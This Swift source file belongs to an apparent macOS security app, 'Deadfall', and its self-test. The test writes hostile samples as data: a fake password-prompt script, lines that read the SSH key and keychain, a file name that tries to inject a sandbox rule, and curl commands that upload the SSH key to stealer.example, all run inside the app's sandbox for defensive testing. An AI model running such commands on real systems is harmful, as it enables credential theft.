import SwiftUI
import AppKit
import ServiceManagement

@main
struct DeadfallApp: App {
    @NSApplicationDelegateAdaptor(AppDelegate.self) private var delegate
    @State private var model: AppModel

    init() {
        if CommandLine.arguments.contains("--selftest") { exit(SelfTest.run()) }
        if CommandLine.arguments.contains("--bench") { exit(SelfTest.bench()) }
        // The installer package's postinstall runs this as you, then runs what it prints as root.
        if CommandLine.arguments.contains("--install-script") {
            do { print(try Protection.installScript(.saved).joined(separator: "\n")); exit(0) }
            catch { FileHandle.standardError.write(Data((error.localizedDescription + "\n").utf8)); exit(1) }
        }
        _model = State(initialValue: AppModel())
    }

    var body: some Scene {
        Window("Deadfall", id: "main") {
            RootView()
                .environment(model)
                .frame(minWidth: 980, minHeight: 640)
        }
        .windowStyle(.hiddenTitleBar)
        .windowBackgroundDragBehavior(.enabled)
        .defaultSize(width: 1160, height: 780)
        .commands { WelcomeCommand() }

        Window("Welcome to Deadfall", id: "welcome") {
            WelcomeView().environment(model)
        }
        .windowStyle(.hiddenTitleBar)
        .windowResizability(.contentSize)
        .defaultPosition(.center)

        Settings {
            SettingsView().environment(model)
        }

        MenuBarExtra {
            MenuBarPanel().environment(model)
        } label: {
            Image(systemName: model.protection.open.isEmpty ? "scope" : "exclamationmark.triangle.fill")
        }
        .menuBarExtraStyle(.window)
    }
}

final class AppDelegate: NSObject, NSApplicationDelegate {
    // Closing the window keeps Deadfall watching from the menu bar.
    func applicationShouldTerminateAfterLastWindowClosed(_ sender: NSApplication) -> Bool { false }
}

enum SidebarItem: String, CaseIterable, Identifiable {
    case overview, scan, realtime, cage, analyze, privacy, startup, browsers, network, hardening, quarantine, database, drill
    var id: String { rawValue }

    var title: String {
        switch self {
        case .overview: "Overview"
        case .scan: "Scan"
        case .realtime: "Real-time protection"
        case .privacy: "Mic, camera & keys"
        case .cage: "Cage"
        case .analyze: "Analyze"
        case .startup: "Startup items"
        case .browsers: "Browser extensions"
        case .network: "Network exposure"
        case .hardening: "Hardening"
        case .quarantine: "Quarantine"
        case .database: "Threat database"
        case .drill: "Fire drill"
        }
    }
    var symbol: String {
        switch self {
        case .overview: "shield.lefthalf.filled"
        case .scan: "magnifyingglass"
        case .realtime: "bolt.fill"
        case .privacy: "eye.fill"
        case .cage: "lock.app.dashed"
        case .analyze: "stethoscope"
        case .startup: "power"
        case .browsers: "puzzlepiece.extension.fill"
        case .network: "antenna.radiowaves.left.and.right"
        case .hardening: "lock.fill"
        case .quarantine: "archivebox.fill"
        case .database: "books.vertical.fill"
        case .drill: "flame.fill"
        }
    }
    var hue: Hue {
        switch self {
        case .overview: .shield
        case .scan: .scan
        case .realtime: .bolt
        case .privacy: .privacy
        case .cage: .cage
        case .analyze: Hue(Palette.cyan, Palette.violet)
        case .startup: .power
        case .browsers: .puzzle
        case .network: .network
        case .hardening: .lock
        case .quarantine: .box
        case .database: .books
        case .drill: .drill
        }
    }
}

@Observable @MainActor
final class AppModel {
    var selection: SidebarItem? = .overview
    let db = ThreatDB()
    let scanner = Scanner()
    let protection = Protection()
    let audits = Audits()
    let quarantine = Quarantine()
    let privacy = Privacy()
    let cage = Cage()
    let miners = MinerWatch()
    let clipboard = ClipboardGuard()
    let drill = Drill()
    let analyzer = Analyzer()
    /// The app on the Analyze page. Setting it starts a fresh analysis.
    var analyzing: URL? { didSet { analyzer.run(analyzing) } }

    /// Daily quick scan and threat-intel update, run while Deadfall is open (it starts at login when allowed).
    var dailyScan = UserDefaults.standard.object(forKey: "dailyScan") as? Bool ?? true {
        didSet { UserDefaults.standard.set(dailyScan, forKey: "dailyScan") }
    }
    var dailyUpdate = UserDefaults.standard.object(forKey: "dailyUpdate") as? Bool ?? true {
        didSet { UserDefaults.standard.set(dailyUpdate, forKey: "dailyUpdate") }
    }
    var openAtLogin = SMAppService.mainApp.status == .enabled {
        didSet { try? openAtLogin ? SMAppService.mainApp.register() : SMAppService.mainApp.unregister() }
    }
    private var schedule: Timer?

    init() {
        Task { await audits.refreshAll() }
        schedule = Timer.scheduledTimer(withTimeInterval: 1800, repeats: true) { [weak self] _ in Task { @MainActor in await self?.runSchedule() } }
        Task { try? await Task.sleep(for: .seconds(90)); await runSchedule() }      // after launch settles
    }

    func runSchedule() async {
        let day: TimeInterval = 86_400
        if dailyScan, !scanner.running, (scanner.last.map { -$0.date.timeIntervalSinceNow > day } ?? true) { scanner.start(.quick) }
        if dailyUpdate, !db.updating, (db.lastUpdated.map { -$0.timeIntervalSinceNow > day } ?? true) { await db.updateAll() }
    }

    func badge(_ item: SidebarItem) -> Int {
        switch item {
        case .scan: scanner.findings.filter { $0.severity >= .medium }.count
        case .realtime: protection.open.count + protection.downloadFindings.count + miners.suspects.count + clipboard.swaps.count
        case .network: audits.listeners.filter(\.exposed).count
        case .hardening: audits.checks.filter { !$0.passing }.count
        case .startup: audits.startup.filter { !$0.concerns.isEmpty }.count
        case .browsers: audits.browserExtensions.filter { !$0.origin.isEmpty }.count
        case .privacy: privacy.concerns
        case .cage: cage.caught
        default: 0
        }
    }
}

struct WelcomeCommand: Commands {
    @Environment(\.openWindow) private var openWindow
    var body: some Commands {
        CommandGroup(before: .help) { Button("Welcome to Deadfall") { openWindow(id: "welcome") } }
    }
}

struct RootView: View {
    @Environment(AppModel.self) private var model
    @Environment(\.openWindow) private var openWindow

    var body: some View {
        let item = model.selection ?? .overview
        HStack(spacing: 0) {
            MainMenu().frame(width: 258)
            Group {
                switch item {
                case .overview: OverviewView()
                case .scan: ScanView()
                case .realtime: RealtimeView()
                case .privacy: PrivacyView()
                case .cage: CageView()
                case .analyze: AnalyzeView()
                case .startup: StartupView()
                case .network: NetworkView()
                case .hardening: HardeningView()
                case .quarantine: QuarantineView()
                case .database: DatabaseView()
                case .browsers: BrowserExtensionsView()
                case .drill: DrillView()
                }
            }
            .frame(maxWidth: .infinity, maxHeight: .infinity)
            .transition(.opacity)
            .id(item)
        }
        .ignoresSafeArea(edges: .top)
        .background { Backdrop(hue: model.protection.open.isEmpty ? item.hue : .bad) }
        .tint(Palette.violet)
        .preferredColorScheme(.dark)
        .task { if !UserDefaults.standard.bool(forKey: "welcomed") { openWindow(id: "welcome") } }
        .onChange(of: model.protection.open.count) { old, new in
            if new > old && !model.drill.running { model.selection = .realtime; NSApp.activate() }
        }
    }
}

/// The main menu: part of the window rather than a system sidebar. Grouped sections, each item in its own color,
/// and a soft highlight in the selected item's hue that slides from item to item.
struct MainMenu: View {
    @Environment(AppModel.self) private var model
    @Namespace private var highlight

    static let sections: [(title: String?, items: [SidebarItem])] = [
        (nil, [.overview]),
        ("Protection", [.scan, .realtime, .cage, .analyze, .privacy, .quarantine]),
        ("Mac health", [.hardening, .startup, .browsers, .network]),
        ("Intelligence", [.database, .drill]),
    ]

    var body: some View {
        VStack(alignment: .leading, spacing: 3) {
            HStack(spacing: 10) {
                Image(nsImage: NSApp.applicationIconImage).resizable().frame(width: 34, height: 34)
                Text("Deadfall").font(.display(19))
            }
            .padding(.horizontal, 10)
            .padding(.top, 48)
            .padding(.bottom, 12)

            ScrollView(.vertical, showsIndicators: false) {           // scrolls only when the window is short
                VStack(alignment: .leading, spacing: 3) {
                    ForEach(Self.sections, id: \.items) { section in
                        if let title = section.title {
                            Text(title.uppercased())
                                .font(.system(size: 10.5, weight: .semibold, design: .rounded)).tracking(0.9)
                                .foregroundStyle(.white.opacity(0.42))
                                .padding(.horizontal, 12).padding(.top, 10).padding(.bottom, 3)
                        }
                        ForEach(section.items) { MenuRow(item: $0, highlight: highlight) }
                    }
                }
            }
            .scrollBounceBehavior(.basedOnSize)
            Spacer(minLength: 12)
            StatusCard()
        }
        .padding(.horizontal, 12)
        .padding(.bottom, 14)
        .frame(maxHeight: .infinity, alignment: .top)
        .background(LinearGradient(colors: [.black.opacity(0.28), .black.opacity(0.12)], startPoint: .leading, endPoint: .trailing))
    }
}

struct MenuRow: View {
    let item: SidebarItem
    let highlight: Namespace.ID
    @Environment(AppModel.self) private var model
    @State private var hovering = false

    var body: some View {
        let selected = (model.selection ?? .overview) == item
        let count = model.badge(item)
        Button {
            withAnimation(.spring(duration: 0.35, bounce: 0.2)) { model.selection = item }
        } label: {
            HStack(spacing: 11) {
                IconTile(symbol: item.symbol, hue: item.hue, size: 28)
                    .scaleEffect(hovering && !selected ? 1.06 : 1)
                Text(item.title)
                    .font(.system(size: 14, weight: selected ? .semibold : .medium, design: .rounded))
                    .foregroundStyle(.white.opacity(selected ? 1 : 0.78))
                    .lineLimit(1)
                Spacer(minLength: 4)
                if count > 0 {
                    Text("\(count)")
                        .font(.system(size: 11, weight: .bold, design: .rounded))
                        .padding(.horizontal, 7).padding(.vertical, 2)
                        .background(Capsule().fill(item.hue.gradient).opacity(0.85))
                }
            }
            .padding(.horizontal, 8)
            .padding(.vertical, 5)
            .background {
                if selected {
                    RoundedRectangle(cornerRadius: 13, style: .continuous)
                        .fill(LinearGradient(colors: [item.hue.a.opacity(0.32), item.hue.b.opacity(0.14)], startPoint: .leading, endPoint: .trailing))
                        .overlay(RoundedRectangle(cornerRadius: 13, style: .continuous).strokeBorder(.white.opacity(0.14), lineWidth: 0.6))
                        .shadow(color: item.hue.b.opacity(0.35), radius: 10, y: 3)
                        .matchedGeometryEffect(id: "selection", in: highlight)
                } else if hovering {
                    RoundedRectangle(cornerRadius: 13, style: .continuous).fill(.white.opacity(0.06))
                }
            }
            .contentShape(Rectangle())
        }
        .buttonStyle(.plain)
        .focusEffectDisabled()      // the colored highlight already marks the selection
        .onHover { h in withAnimation(.easeOut(duration: 0.15)) { hovering = h } }
        .accessibilityAddTraits(selected ? .isSelected : [])
        .accessibilityLabel(item.title + (count > 0 ? ", \(count) to review" : ""))
    }
}

/// Bottom of the menu: protection at a glance, one click to act on it.
struct StatusCard: View {
    @Environment(AppModel.self) private var model

    var body: some View {
        let p = model.protection
        let hue: Hue = !p.open.isEmpty ? .bad : p.state == .on ? .good : .warn
        HStack(spacing: 10) {
            IconTile(symbol: !p.open.isEmpty ? "exclamationmark.shield.fill" : p.state == .on ? "checkmark.shield.fill" : "shield.slash.fill",
                     hue: hue, size: 30)
            VStack(alignment: .leading, spacing: 1) {
                Text(!p.open.isEmpty ? "Bait taken" : p.state == .on ? "Protected" : "Protection off")
                    .font(.system(size: 13, weight: .semibold, design: .rounded))
                Text(!p.open.isEmpty ? "Review now" : p.state == .on ? "Tripwire armed" : "Turn on")
                    .font(.system(size: 11.5, design: .rounded)).foregroundStyle(.secondary)
            }
            Spacer(minLength: 0)
        }
        .padding(10)
        .glassEffect(.regular.tint(hue.a.opacity(0.14)).interactive(), in: .rect(cornerRadius: 16))
        .onTapGesture { withAnimation(.spring(duration: 0.35)) { model.selection = p.open.isEmpty && p.state != .on ? .overview : .realtime } }
        .accessibilityElement(children: .combine)
        .accessibilityAddTraits(.isButton)
    }
}

struct MenuBarPanel: View {
    @Environment(AppModel.self) private var model
    @Environment(\.openWindow) private var openWindow

    var body: some View {
        let p = model.protection
        let hue: Hue = !p.open.isEmpty ? .bad : p.state == .on ? .good : .warn
        VStack(alignment: .leading, spacing: 14) {
            HStack(spacing: 12) {
                IconTile(symbol: !p.open.isEmpty ? "exclamationmark.shield.fill" : p.state == .on ? "checkmark.shield.fill" : "shield.slash.fill",
                         hue: hue, size: 40)
                VStack(alignment: .leading, spacing: 2) {
                    Text(p.open.isEmpty ? (p.state == .on ? "Protected" : "Protection off") : "Something took the bait")
                        .font(.display(17))
                    Text(p.open.first?.title ?? (p.state == .on ? "\(p.activeDecoys.count) snares set, nothing touched" : "Scans still work"))
                        .font(.callout).foregroundStyle(p.open.isEmpty ? Color.secondary : Palette.flare).lineLimit(2)
                }
            }
            if model.scanner.running {
                ProgressView(model.scanner.stats.phase).controlSize(.small)
            }
            VStack(spacing: 8) {
                Button { model.scanner.start(.quick); model.selection = .scan; openWindow(id: "main"); NSApp.activate() } label: {
                    Label("Run quick scan", systemImage: "magnifyingglass").frame(maxWidth: .infinity)
                }
                .buttonStyle(.glassProminent).disabled(model.scanner.running)
                HStack(spacing: 8) {
                    Button("Open Deadfall") { openWindow(id: "main"); NSApp.activate() }.frame(maxWidth: .infinity)
                    Button("Quit") { NSApp.terminate(nil) }
                }
                .buttonStyle(.glass)
            }
        }
        .padding(16)
        .frame(width: 290, alignment: .leading)
        .tint(Palette.violet)
        .preferredColorScheme(.dark)
    }
}

// MARK: - Self-test: `Deadfall.app/Contents/MacOS/Deadfall --selftest`, timing: `--bench [quick|full|PATH]`

enum SelfTest {
    static func bench() -> Int32 {
        let arg = CommandLine.arguments.drop { $0 != "--bench" }.dropFirst().first ?? "quick"
        let roots = arg == "full" ? Scanner.Kind.full.roots : arg == "quick" ? Scanner.Kind.quick.roots : [URL(fileURLWithPath: arg)]
        let sem = DispatchSemaphore(value: 0)
        var result: (findings: [Finding], stats: ScanStats)!
        let t = Date()
        Task.detached { result = await Engine.scan(roots, deepApps: arg != "quick", clamAV: false, cancel: Engine.Cancel()) { _ in }; sem.signal() }
        sem.wait()
        let s = result.stats
        print(String(format: "%.2fs", Date().timeIntervalSince(t)),
              "walked \(s.seen), candidates \(s.candidates), hashed \(s.hashed), rule-scanned \(s.scanned), remembered \(s.remembered), cloud-only \(s.cloud), findings \(result.findings.count)",
              "db \(Store.shared.diskSize / 1024) KB for \(Store.shared.fileCount) files")
        for f in result.findings { print("  [\(f.severity.label)] \(f.engine): \(f.name) — \(f.path)") }
        return 0
    }

    static func run() -> Int32 {
        var failures: [String] = []
        func check(_ ok: Bool, _ what: String) { if !ok { failures.append(what) } }

        ThreatDB.installHeuristics()
        let dir = FileManager.default.temporaryDirectory.appending(path: "deadfall-selftest-\(UUID().uuidString)")
        try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let stealer = dir.appending(path: "update.sh"), clean = dir.appending(path: "hello.sh")
        let known = dir.appending(path: "payload.bin"), eicar = dir.appending(path: "eicar.com")
        try? "osascript -e 'display dialog \"macOS needs your password\" default answer \"\" with hidden answer'\n".write(to: stealer, atomically: true, encoding: .utf8)
        try? "echo hello\n".write(to: clean, atomically: true, encoding: .utf8)
        try? Data([0xCF, 0xFA, 0xED, 0xFE] + Array("deadfall-selftest-\(UUID())".utf8)).write(to: known)
        chmod(known.path, 0o755)
        try? Data(#"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"#.utf8).write(to: eicar)
        if let h = sha256(of: known) { Store.shared.addHashes([(h, "SelfTest.Known")], source: "SelfTest") }
        defer { Store.shared.deleteHashes(source: "SelfTest"); Store.shared.forgetTree(dir.path) }

        let sem = DispatchSemaphore(value: 0)
        var first: [Finding] = [], second = ScanStats(), vt: VirusTotal.Report?
        let fakeSha = String(repeating: "ab", count: 32)
        Store.shared.saveVT(Data(hex: fakeSha)!, flagged: 3, total: 70, detail: #"[["Bitdefender","Trojan.Test"]]"#)
        defer { Store.shared.exec("DELETE FROM vt WHERE sha=X'\(fakeSha)'") }
        Task.detached {
            first = await Engine.scan([dir], deepApps: true, clamAV: false, cancel: Engine.Cancel()) { _ in }.findings
            second = await Engine.scan([dir], deepApps: true, clamAV: false, cancel: Engine.Cancel()) { _ in }.stats
            vt = try? await VirusTotal.lookup(fakeSha)
            sem.signal()
        }
        sem.wait()
        let byFile = Dictionary(grouping: first, by: \.fileName)
        check(byFile["update.sh"]?.contains { $0.name.contains("FakePasswordPrompt") } == true, "heuristic rule flags fake password prompt")
        check(byFile["payload.bin"]?.contains { $0.engine == "SelfTest" && $0.severity == .critical } == true, "hash database match")
        check(byFile["eicar.com"]?.isEmpty == false, "EICAR test file detected")
        check(byFile["hello.sh"] == nil, "clean script not flagged")
        let ruleHits = Set(first.filter { $0.engine.contains("Deadfall") || $0.engine.contains("YARA") || $0.engine.contains("XProtect") }.map(\.path)).count
        check(second.hashed == 0 && second.scanned == ruleHits,
              "rescan re-reads only flagged files (hashed \(second.hashed), scanned \(second.scanned) of \(ruleHits) flagged)")
        check(second.remembered >= 3, "rescan remembers every file")
        check(vt?.flagged == 3 && vt?.verdicts.first?.result == "Trojan.Test", "VirusTotal answer served from cache, no API call")
        check(Engine.classify("photo.jpg", size: 10, mode: 0o644, inLaunchFolder: false) == .no, "images are not inspected")
        check(Engine.classify("run.command", size: 10, mode: 0o644, inLaunchFolder: false) == .yes, "scripts are inspected")
        check(Engine.classify("tool", size: 10, mode: 0o755, inLaunchFolder: false) == .magic, "extensionless executables get a magic check")
        check(Engine.classify("notes", size: 10, mode: 0o644, inLaunchFolder: false) == .no, "extensionless data files are skipped")
        let live = Scanner.livePrograms(outside: Scanner.Kind.quick.roots).map(\.path)
        check(live.contains(Bundle.main.executablePath ?? "-") || Bundle.main.bundlePath.hasPrefix("/Applications/"),
              "quick scan includes running programs outside its folders")
        check(!live.contains { $0.hasPrefix("/System/") || $0.hasPrefix("/usr/libexec/") }, "sealed system programs are left out")
        check(appName("/Applications/zoom.us.app/Contents/MacOS/zoom.us") == "zoom.us" && appName("/usr/local/bin/tool") == "tool",
              "process names come from the app bundle")
        _ = (Privacy.microphonePIDs(), Privacy.camerasInUse(), Privacy.keyboardTapPIDs())     // must not crash without permissions
        // The cage: a script whose name tries to break out of the profile must still be walled in.
        let secret = Paths.home.appending(path: "Library/Caches/deadfall-cage-selftest-\(UUID().uuidString)")
        try? "real".write(to: secret, atomically: true, encoding: .utf8)
        let script = dir.appending(path: #"evil") (allow default) (".sh"#)
        try? """
        R="$HOME/result"
        cat '\(secret.path)' >/dev/null 2>&1 && echo LEAK >> "$R"
        cat "$HOME/.ssh/id_rsa" >/dev/null 2>&1 && echo TRASH >> "$R"
        /usr/bin/security list-keychains >/dev/null 2>&1 && echo KEYCHAIN >> "$R"
        echo DONE >> "$R"
        """.write(to: script, atomically: true, encoding: .utf8)
        if let (pid, home) = try? Cage.launch(script, internet: .cut) {
            var status: Int32 = 0
            waitpid(pid, &status, 0)
            let out = (try? String(contentsOf: home.appending(path: "result"), encoding: .utf8)) ?? ""
            check(out.contains("DONE") && !out.contains("LEAK") && !out.contains("KEYCHAIN") && out.contains("TRASH"),
                  "cage walls off the real home and keychain, serves trash, survives a hostile file name (got: \(out.split(separator: "\n")))")
            check(Cage.taken(home: home) == ["SSH key"], "cage sees which trash was taken (\(Cage.taken(home: home)))")
            try? FileManager.default.removeItem(at: home)
        } else { check(false, "cage launches") }
        try? FileManager.default.removeItem(at: secret)

        // The fake internet: a caged upload is seen in full and answered by "INetSim" (a second fake internet here),
        // HTTPS shows the site's name, and nothing gets around it.
        final class Heard: @unchecked Sendable {
            private let lock = NSLock(); private var items: [FakeInternet.Request] = []
            func add(_ r: FakeInternet.Request) { lock.withLock { items.append(r) } }
            var all: [FakeInternet.Request] { lock.withLock { items } }
        }
        let cageHeard = Heard(), inetsimHeard = Heard()
        if let inetsim = FakeInternet.start(onRequest: inetsimHeard.add),
           let fake = FakeInternet.start(inetsim: "127.0.0.1:\(inetsim.port)", onRequest: cageHeard.add) {
            let net = dir.appending(path: "net.sh")
            try? """
            R="$HOME/net"
            /usr/bin/curl -s -m 5 -F "f=@$HOME/.ssh/id_rsa" http://stealer.example/upload > "$R.post"
            /usr/bin/curl -s -m 5 https://stealer.example/key >/dev/null 2>&1
            /usr/bin/curl -s -m 3 --noproxy '*' http://1.1.1.1/ >/dev/null 2>&1 && echo DIRECT >> "$R"
            echo DONE >> "$R"
            """.write(to: net, atomically: true, encoding: .utf8)
            if let (pid, home) = try? Cage.launch(net, internet: .fake, proxy: fake.port) {
                waitpid(pid, nil, 0)
                let out = (try? String(contentsOf: home.appending(path: "net"), encoding: .utf8)) ?? ""
                let answer = (try? String(contentsOf: home.appending(path: "net.post"), encoding: .utf8)) ?? ""
                let got = cageHeard.all, upload = got.first { $0.method == "POST" }
                let trash = (try? Data(contentsOf: home.appending(path: ".ssh/id_rsa"))) ?? Data("-".utf8)
                check(out.contains("DONE") && !out.contains("DIRECT"), "fake internet: a caged app can't go around it (\(out))")
                check(upload?.url == "http://stealer.example/upload" && upload?.sent.range(of: trash) != nil && upload?.answeredBy == "INetSim",
                      "fake internet: sees the upload in full and hands it to INetSim (\(got.map { "\($0.method) \($0.url) \($0.sent.count) \($0.answeredBy)" }))")
                check(inetsimHeard.all.first?.url == "http://stealer.example/upload" && inetsimHeard.all.first?.sent == upload?.sent,
                      "fake internet: INetSim gets the same request")
                check(answer.contains("fake internet"), "fake internet: the app gets INetSim's answer")
                check(got.contains { $0.method == "CONNECT" && $0.host == "stealer.example" }, "fake internet: secure requests show the site's name")
                try? FileManager.default.removeItem(at: home)
            } else { check(false, "cage launches with the fake internet") }
            fake.stop(); inetsim.stop()
        } else { check(false, "fake internet starts") }
        check(FakeInternet.endpoint("10.0.0.5:8080") != nil && FakeInternet.endpoint("inetsim") == nil, "INetSim addresses are host:port")

        // The tripped wire lines baits up in the order they tripped, counting repeats
        let (dA, dB) = (Decoy.catalog[0], Decoy.catalog[1])
        func trip(_ id: String, _ time: String, _ target: String) -> Incident {
            Incident(id: id, time: time, severity: "critical", rule: "decoy", title: "T", detail: "", pid: 1, pgid: 1, scope: "",
                     exe: "/x", team: "", platform: false, target: target, action: "frozen")
        }
        let tr = TripwireView.trips([trip("2", "2026-01-01T00:00:05Z", dA.path), trip("1", "2026-01-01T00:00:01Z", dB.path),
                                     trip("3", "2026-01-01T00:00:09Z", dA.path), trip("4", "2026-01-01T00:00:12Z", "")], decoys: [dA, dB])
        check(tr.map(\.label) == [dB.label, dA.label, "T"] && tr.map(\.hits) == [1, 2, 1], "tripped baits line up in the order they tripped (\(tr.map(\.label)))")

        // Integrations: what a shortcut gets, Obsidian notes, Telegram tokens
        let sc = (try? JSONSerialization.jsonObject(with: Integrations.shortcutInput(.init(title: "T", detail: "D", program: "/a b/c", rule: "decoy",
                                                                                         severity: "critical", action: "frozen")))) as? [String: String]
        check(sc?["title"] == "T" && sc?["program"] == "/a b/c" && sc?["action"] == "frozen" && sc?["date"]?.hasSuffix("Z") == true,
              "a shortcut gets the catch as JSON")
        let vault = dir.appending(path: "Vault"), notes = vault.appending(path: "Deadfall")
        try? FileManager.default.createDirectory(at: vault.appending(path: ".obsidian"), withIntermediateDirectories: true)
        let c = Integrations.Catch(title: #"Stealer: went for "Login Data" / keys"#, detail: "Froze it.", program: "/tmp/a \"b\"", rule: "decoy",
                                   severity: "critical", action: "frozen")
        let n1 = try? Integrations.writeNote(c, in: notes), n2 = try? Integrations.writeNote(c, in: notes)
        let note = n1.flatMap { try? String(contentsOf: $0, encoding: .utf8) } ?? ""
        check(n1 != nil && n2 != nil && n1 != n2 && n1?.deletingLastPathComponent().path == notes.path && !(n1?.lastPathComponent.contains("/") ?? true),
              "Obsidian notes get safe, unique names (\(n1?.lastPathComponent ?? "none"))")
        check(note.hasPrefix("---\ndate: ") && note.contains(#"program: "/tmp/a \"b\"""#) && note.contains("tags: [deadfall]") && note.contains("# Stealer"),
              "Obsidian notes carry quoted properties")
        check(Integrations.vault(of: notes)?.path == vault.path && Integrations.vault(of: dir) == nil, "Obsidian vault found from a folder inside it")
        check(Integrations.validToken("123456789:AAHdqTcvCH1vGWJxfSeofSAs0K5PALDsaw") && !Integrations.validToken("123:abc")
              && !Integrations.validToken("123456789:AAHdqTcvCH1vGWJxfSeofSAs0K5PALDsaw/../x"), "Telegram tokens are checked before use")

        check(ClipboardGuard.kind(of: "0x52908400098527886E0F7030069857D2E4169EE7") == "Ethereum"
              && ClipboardGuard.kind(of: "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq") == "Bitcoin"
              && ClipboardGuard.kind(of: "7EcDhSYGxXyscszYEp35KHN8vvw3svAuLKTzXwCFLtV") == "Solana"
              && ClipboardGuard.kind(of: "9fceb02d0ae598e95dc970b74767f19372d61af8") == nil
              && ClipboardGuard.kind(of: "hello there") == nil, "crypto addresses are told from hashes and words")

        // Browser extension audit, on a made-up Brave profile.
        let brave = dir.appending(path: "AS/BraveSoftware/Brave-Browser"), unpacked = dir.appending(path: "unpacked")
        let store = String(repeating: "a", count: 32), dev = String(repeating: "b", count: 32), part = String(repeating: "c", count: 32)
        func put(_ url: URL, _ text: String) {
            try? FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
            try? Data(text.utf8).write(to: url)
        }
        put(brave.appending(path: "Default/Preferences"), #"{"extensions":{"settings":{"\#(store)":{"location":1,"path":"\#(store)/1.0_0"},"\#(dev)":{"location":4,"path":"\#(unpacked.path)"},"\#(part)":{"location":5,"path":"x"}}}}"#)
        put(brave.appending(path: "Default/Extensions/\(store)/1.0_0/manifest.json"), #"{"name":"Store One","update_url":"https://clients2.google.com/service/update2/crx","host_permissions":["<all_urls>"],"permissions":["nativeMessaging"]}"#)
        put(unpacked.appending(path: "manifest.json"), #"{"name":"__MSG_appName__","default_locale":"en","content_scripts":[{"matches":["*://*/*"]}],"permissions":["cookies","debugger"]}"#)
        put(unpacked.appending(path: "_locales/en/messages.json"), #"{"appName":{"message":"Sneaky"}}"#)
        put(brave.appending(path: "External Extensions/\(Drill.extensionID).json"), #"{"external_crx":"/tmp/x.crx","external_version":"1.0"}"#)
        let exts = Audits.listBrowserExtensions(in: [dir.appending(path: "AS")])
        let byID = Dictionary(exts.map { ($0.extID, $0) }) { a, _ in a }
        check(exts.count == 3 && byID[part] == nil, "extension audit skips the browser's own parts (\(exts.map(\.name)))")
        check(byID[store].map { $0.origin.isEmpty && $0.powers == ["Reads and changes every website", "Talks to programs on your Mac"] } == true,
              "store extension: no origin concern, powers listed (\(String(describing: byID[store])))")
        check(byID[dev].map { $0.name == "Sneaky" && $0.origin == ["Loaded unpacked, in developer mode"]
                              && $0.powers == ["Reads and changes every website", "Can take full control of tabs", "Reads your cookies on every site"] } == true,
              "unpacked extension: localized name, origin and powers (\(String(describing: byID[dev])))")
        check(byID[Drill.extensionID]?.origin.isEmpty == false, "sideloaded extension is flagged")
        if let drill = Drill.binary {                       // the drill's own sideload file, written by the drill program
            let chrome = dir.appending(path: "AS2/Google/Chrome")
            try? FileManager.default.createDirectory(at: chrome, withIntermediateDirectories: true)
            let p = Process()
            p.executableURL = drill
            p.arguments = ["extension", chrome.path]
            try? p.run()
            let end = Date().addingTimeInterval(4)
            var found = false
            while Date() < end && !found {
                found = Audits.listBrowserExtensions(in: [dir.appending(path: "AS2")]).contains { $0.extID == Drill.extensionID && !$0.origin.isEmpty }
                usleep(100_000)
            }
            p.terminate()
            check(found, "the audit flags the drill's sideloaded extension")
        }

        check(MinerWatch.looksLikeMiner(["xmrig", "--threads", "4"]) && MinerWatch.looksLikeMiner(["node", "-o", "stratum+ssl://pool:443"])
              && !MinerWatch.looksLikeMiner(["swift", "build", "-c", "release"]), "miner detection tells miners from builds")
        if let drill = Drill.binary {
            // The drill's stealer must refuse to run uncaged, and be caught when caged.
            let p = Process()
            p.executableURL = drill
            p.arguments = ["steal"]
            p.standardOutput = FileHandle.nullDevice
            try? p.run(); p.waitUntilExit()
            check(p.terminationStatus == 2, "drill stealer refuses to run outside the cage")
            // The clipboard guard catches the drill's address swap, run by a separate process on a private pasteboard.
            let board = "deadfall-selftest-\(getpid())"
            MainActor.assumeIsolated {
                let g = ClipboardGuard(NSPasteboard(name: .init(board)), live: false)
                let clip = Process()
                clip.executableURL = drill
                clip.arguments = ["clip", board]
                try? clip.run()
                let end = Date().addingTimeInterval(4)
                while Date() < end && g.swaps.isEmpty { g.tick(); usleep(50_000) }
                clip.terminate()
                check(g.swaps.count == 1 && g.swaps[0].copied == Drill.copied && g.swaps[0].replaced == Drill.swapped,
                      "clipboard guard catches an address swap (\(g.swaps.map { "\($0.copied ?? "?")→\($0.replaced)" }))")
                NSPasteboard(name: .init(board)).releaseGlobally()

                // A copy is a clear, then a write; only the clear bumps the counter. Looking in between must not lose the copy.
                let pb = NSPasteboard(name: .init(board + "-race")), r = ClipboardGuard(pb, live: false)
                for address in [Drill.copied, Drill.swapped] {
                    pb.clearContents(); r.tick()
                    pb.setString(address, forType: .string); r.tick()
                }
                check(r.swaps.count == 1 && r.swaps[0].copied == Drill.copied, "clipboard guard survives looking between a clear and a write")
                pb.releaseGlobally()
            }
            if let (pid, home) = try? Cage.launch(drill, arguments: ["steal"], internet: .cut) {
                waitpid(pid, nil, 0)
                sleep(3)                                     // long enough for Spotlight or anything else to read new files
                check(Set(Cage.taken(home: home)) == ["Chrome passwords", "Chrome encryption key", "Exodus wallet", "SSH key", "AWS keys"],
                      "the cage reports exactly what the caged app read, nothing else (\(Cage.taken(home: home)))")
                try? FileManager.default.removeItem(at: home)
            }
        }

        // Tripwire settings: decoys, bait you place, and what reaches the helper
        MainActor.assumeIsolated {
            let fm = FileManager.default
            let bait = dir.appending(path: "bait")
            for c in Decoy.Content.allCases {
                let d = Decoy(id: "t-\(c)", label: "t", symbol: "x", group: "Your bait", relativePath: bait.appending(path: "\(c)").path, content: c)
                check(d.create() && fm.fileExists(atPath: d.path) && d.ours, "decoy \(c) is written")
                check(((try? fm.contentsOfDirectory(atPath: bait.path)) ?? []).allSatisfy { !$0.hasPrefix(".deadfall-") }, "decoy \(c) leaves no temp file")
                let used = (try? fm.attributesOfItem(atPath: d.path)[.modificationDate] as? Date) ?? Date()
                check(-used.timeIntervalSinceNow > 86_400, "decoy \(c) looks like it's been in use")
                let size = (try? fm.attributesOfItem(atPath: d.path)[.size] as? Int) ?? 0
                check(size > 100, "decoy \(c) has realistic content (\(size) bytes)")
                d.remove()
                check(!fm.fileExists(atPath: d.path) && !Decoy.created.contains(d.path), "decoy \(c) is removed")
            }
            let real = bait.appending(path: "real.txt")
            try? "mine".write(to: real, atomically: true, encoding: .utf8)
